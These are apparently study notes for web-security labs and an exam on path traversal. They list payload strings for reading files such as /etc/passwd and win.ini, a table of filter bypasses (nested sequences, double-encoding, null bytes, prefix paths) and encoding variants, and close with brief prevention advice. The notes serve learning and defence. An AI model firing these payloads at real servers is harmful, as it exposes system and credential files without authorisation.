# Path Traversal: Technique Notes

> Read (sometimes write) arbitrary files on the server by escaping the intended directory. Target param is usually a file/image loader: `filename`, `file`, `path`, `page`, `doc`, `template`.

---

## 0. Baseline
Find a param that loads a file (e.g. `GET /image?filename=218.png`). Goal file: `/etc/passwd` (Linux) or `..\..\..\windows\win.ini` (Windows). `../` = up one dir; from `/var/www/images/` three `../` reach root.

```
filename=../../../etc/passwd
filename=..\..\..\windows\win.ini
```

## 1. Bypass ladder (try in order when the simple case is blocked)
Each rung maps to a lab:

| Defense | Bypass | Payload |
|---|---|---|
| none | plain traversal | `../../../etc/passwd` |
| sequences blocked | **absolute path** | `/etc/passwd` |
| `../` stripped once (non-recursive) | **nested** `....//` | `....//....//....//etc/passwd` |
| strip then URL-decode (superfluous decode) | **double-encode** | `..%252f..%252f..%252fetc/passwd` |
| must start with base folder | **prefix base** then traverse | `/var/www/images/../../../etc/passwd` |
| must end with extension | **null byte** | `../../../etc/passwd%00.png` |

## 2. Encoding variants to try
```
%2e%2e%2f           → ../        (single URL-encode)
%252e%252e%252f     → ../        (double URL-encode)
..%c0%af            → ../        (overlong UTF-8)
..%ef%bc%8f         → ../        (unicode fullwidth slash)
..%255c             → ..\        (encoded backslash, Windows)
```
Burp Intruder → "Fuzzing - path traversal" wordlist covers most of these.

## 3. Notes

- Windows accepts both `/` and `\`.
- Combine techniques: nested + encoded (`....%2f%2f`), prefix + null byte, etc.
- Writable traversal (rarer) → upload/overwrite → RCE.

## 4. Exam one-liners
```
../../../etc/passwd                    → simple
/etc/passwd                            → absolute (sequences blocked)
....//....//....//etc/passwd           → non-recursive strip
..%252f..%252f..%252fetc/passwd        → superfluous decode
/var/www/images/../../../etc/passwd    → start-of-path check
../../../etc/passwd%00.png             → extension check (null byte)
```

## 5. Prevention
Don't feed user input to filesystem APIs. If unavoidable: validate (allowlist / alphanumeric only), then canonicalize and confirm the resolved path starts with the base dir (`file.getCanonicalPath().startsWith(BASE_DIRECTORY)`).
